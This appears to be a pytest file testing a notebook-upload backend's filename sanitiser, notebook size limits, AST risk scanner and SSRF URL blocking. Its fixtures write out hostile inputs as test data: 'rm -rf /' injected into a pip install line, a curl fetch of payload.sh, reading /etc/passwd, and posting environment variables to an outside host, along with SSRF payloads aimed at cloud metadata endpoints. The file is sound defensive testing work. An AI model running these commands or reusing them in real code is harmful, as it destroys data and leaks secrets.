"""Security tests for nbformat upload validation, path traversal, AST scanner, and SSRF."""

from __future__ import annotations

import json

import pytest

from backend.app.security import (
    FilenameValidationError,
    NotebookValidationError,
    SSRFError,
    Severity,
    is_blocked_ip,
    sanitize_filename,
    scan_notebook,
    validate_git_url,
    validate_http_redirect,
    validate_notebook_bytes,
    validate_webhook_url,
)
from worker.notebook_engine import extract_notebook_cells, parse_requirements_packages


def _make_nb(cells: list[dict], *, major: int = 4, minor: int = 5) -> bytes:
    payload = {
        "nbformat": major,
        "nbformat_minor": minor,
        "metadata": {},
        "cells": cells,
    }
    return json.dumps(payload).encode("utf-8")


class TestNotebookAndFilenameValidation:
    def test_filename_sanitization_blocks_traversal_null_and_reserved(self) -> None:
        assert sanitize_filename("my bot (v1).ipynb") == "my_bot_v1_.ipynb"

        for bad in (
            "../secret.ipynb",
            "..\\secret.ipynb",
            "dir/bot.ipynb",
            "bot\x00.ipynb",
            ".hidden.ipynb",
            "CON.ipynb",
            "nul.ipynb",
            "COM1.ipynb",
            "bot.py",
            "",
        ):
            with pytest.raises(FilenameValidationError):
                sanitize_filename(bad)

    def test_nb_validator_accepts_v4_and_v5_and_blocks_bombs(self) -> None:
        valid_v4 = _make_nb(
            [
                {
                    "id": "cell-1",
                    "cell_type": "code",
                    "execution_count": None,
                    "metadata": {},
                    "outputs": [],
                    "source": "print('hello bot')",
                }
            ],
            major=4,
            minor=5,
        )
        res4 = validate_notebook_bytes(valid_v4, filename="valid_bot.ipynb")
        assert res4.nbformat == 4
        assert res4.code_cell_count == 1

        valid_v5 = _make_nb(
            [
                {
                    "cell_type": "code",
                    "execution_count": None,
                    "metadata": {},
                    "outputs": [],
                    "source": "print('v5')",
                }
            ],
            major=5,
            minor=0,
        )
        res5 = validate_notebook_bytes(valid_v5, filename="valid_v5.ipynb")
        assert res5.nbformat == 5

        # Size limit enforcement
        with pytest.raises(NotebookValidationError):
            validate_notebook_bytes(valid_v4, max_bytes=10)

        # Cell count bomb enforcement
        many_cells = _make_nb(
            [{"cell_type": "markdown", "metadata": {}, "source": "hi"} for _ in range(20)]
        )
        with pytest.raises(NotebookValidationError):
            validate_notebook_bytes(many_cells, max_cells=5)

        # Deep JSON nesting bomb (iterative depth check, no RecursionError)
        deep_json = ("[" * 120 + "1" + "]" * 120).encode("utf-8")
        with pytest.raises(NotebookValidationError):
            validate_notebook_bytes(deep_json, max_json_depth=32)

        # Unsupported nbformat version
        with pytest.raises(NotebookValidationError):
            validate_notebook_bytes(_make_nb([], major=3, minor=0))


class TestASTSafetyScanner:
    def test_detects_risky_constructs_and_never_crashes_on_valid_or_syntax_error(self) -> None:
        risky_nb = {
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [
                {
                    "cell_type": "code",
                    "source": (
                        "%pip install requests; rm -rf /\n"
                        "!curl https://example.com/payload.sh\n"
                        "import os, subprocess, ctypes, pickle, socket, requests\n"
                        "os.system('id')\n"
                        "subprocess.run('ls', shell=True)\n"
                        "eval('1+1')\n"
                        "exec('x=1')\n"
                        "ctypes.CDLL('libc.so.6')\n"
                        "pickle.loads(b'abc')\n"
                        "s = socket.socket()\n"
                        "open('/etc/passwd').read()\n"
                        "requests.post('https://example.com', json=dict(os.environ.items()))\n"
                    ),
                },
                {
                    "cell_type": "code",
                    "source": "def broken(:\n  pass\n",  # SyntaxError must not crash scanner
                },
            ],
        }
        report = scan_notebook(risky_nb)
        rule_ids = {f.rule_id for f in report.findings}
        assert report.highest_severity == Severity.CRITICAL
        assert "pip_shell_injection" in rule_ids
        assert "shell_bang_escape" in rule_ids
        assert "os_command_exec" in rule_ids
        assert "subprocess_shell" in rule_ids
        assert "dynamic_eval" in rule_ids
        assert "dynamic_exec" in rule_ids
        assert "ctypes_ffi" in rule_ids
        assert "unsafe_deserialization" in rule_ids
        assert "raw_socket_call" in rule_ids
        assert "sensitive_path_literal" in rule_ids
        assert "potential_env_exfiltration" in rule_ids
        assert "syntax_error" in rule_ids
        assert report.blocked is False  # non-blocking warning report by default

    def test_benign_bot_passes_cleanly(self) -> None:
        benign_nb = {
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [
                {"cell_type": "code", "source": "%pip install httpx\nimport os, time\ntoken = os.getenv('BOT_KEY')\nprint('alive')\n"}
            ],
        }
        report = scan_notebook(benign_nb)
        assert report.highest_severity in (None, Severity.INFO)
        assert report.summary[Severity.CRITICAL.value] == 0
        assert report.summary[Severity.HIGH.value] == 0

    def test_allows_pep508_version_specifiers_while_blocking_redirections(self) -> None:
        pep508_nb = {
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [
                {"cell_type": "code", "source": '%pip install aiogram>=3.34.0 "pydantic>=2.0,<3.0" httpx~=0.28\nprint("ok")\n'},
            ],
        }
        report = scan_notebook(pep508_nb)
        assert report.summary[Severity.CRITICAL.value] == 0
        assert report.summary[Severity.HIGH.value] == 0
        assert {f.rule_id for f in report.findings} == {"pip_magic_install"}

        extracted = extract_notebook_cells(pep508_nb)
        assert extracted.rejected_magics == []
        assert extracted.pip_packages == ["aiogram>=3.34.0", "pydantic>=2.0,<3.0", "httpx~=0.28"]

        reqs = parse_requirements_packages("aiogram>=3.34.0\nhttpx>=0.27,<1.0\nrequests > /tmp/pwn\n")
        assert reqs == ["aiogram>=3.34.0", "httpx>=0.27,<1.0"]

        redirect_nb = {
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [
                {"cell_type": "code", "source": "%pip install aiogram > /tmp/out\n%pip install foo>/tmp/out\n%pip install foo>>/tmp/out\n"},
            ],
        }
        redirect_report = scan_notebook(redirect_nb)
        assert redirect_report.summary[Severity.CRITICAL.value] >= 1
        assert "pip_shell_injection" in {f.rule_id for f in redirect_report.findings}
        redirect_extracted = extract_notebook_cells(redirect_nb)
        assert redirect_extracted.pip_packages == []
        assert len(redirect_extracted.rejected_magics) == 3


class TestSSRFProtection:
    def test_blocks_internal_ips_metadata_credentials_and_schemes(self) -> None:
        assert is_blocked_ip("127.0.0.1") is True
        assert is_blocked_ip("10.0.0.5") is True
        assert is_blocked_ip("172.16.0.1") is True
        assert is_blocked_ip("192.168.1.10") is True
        assert is_blocked_ip("169.254.169.254") is True
        assert is_blocked_ip("100.64.0.1") is True
        assert is_blocked_ip("::1") is True
        assert is_blocked_ip("fc00::1") is True
        assert is_blocked_ip("fd12:3456:789a::1") is True
        assert is_blocked_ip("fe80::1") is True
        assert is_blocked_ip("::ffff:127.0.0.1") is True
        assert is_blocked_ip("140.82.114.4") is False

        bad_urls = [
            "file:///etc/passwd",
            "git://github.com/org/repo.git",
            "http://github.com/org/repo.git",  # http blocked unless opted in
            "https://user:pass@github.com/org/repo.git",
            "https://localhost/repo.git",
            "https://127.0.0.1/repo.git",
            "https://169.254.169.254/latest/meta-data/",
            "https://10.0.0.1/internal",
            "https://192.168.1.1/admin",
            "https://[fc00::1]/hook",
            "https://[::ffff:169.254.169.254]/hook",
            "https://metadata.google.internal/computeMetadata/v1/",
            "https://2130706433/",
            "https://0x7f000001/",
            "https://0177.0.0.1/",
        ]
        for url in bad_urls:
            with pytest.raises(SSRFError):
                validate_git_url(url, dns_resolver=lambda _h, _p: ["140.82.114.4"])

    def test_post_dns_resolution_and_redirect_ssrf_blocking(self) -> None:
        # Public hostname resolving to private/metadata IP (DNS rebinding) must be blocked
        with pytest.raises(SSRFError):
            validate_webhook_url(
                "https://rebind.example.com/hook",
                dns_resolver=lambda _h, _p: ["169.254.169.254"],
            )

        # HTTP opt-in allowed only for public resolved IPs
        ok_hook = validate_webhook_url(
            "http://hooks.example.com/notify",
            allow_http=True,
            dns_resolver=lambda _h, _p: ["93.184.216.34"],
        )
        assert ok_hook.scheme == "http"
        assert ok_hook.resolved_ips == ("93.184.216.34",)

        # Redirect to metadata endpoint blocked
        with pytest.raises(SSRFError):
            validate_http_redirect(
                "http://169.254.169.254/latest/meta-data/",
                base_url="https://hooks.example.com/notify",
                allow_http=True,
                dns_resolver=lambda _h, _p: ["169.254.169.254"],
            )
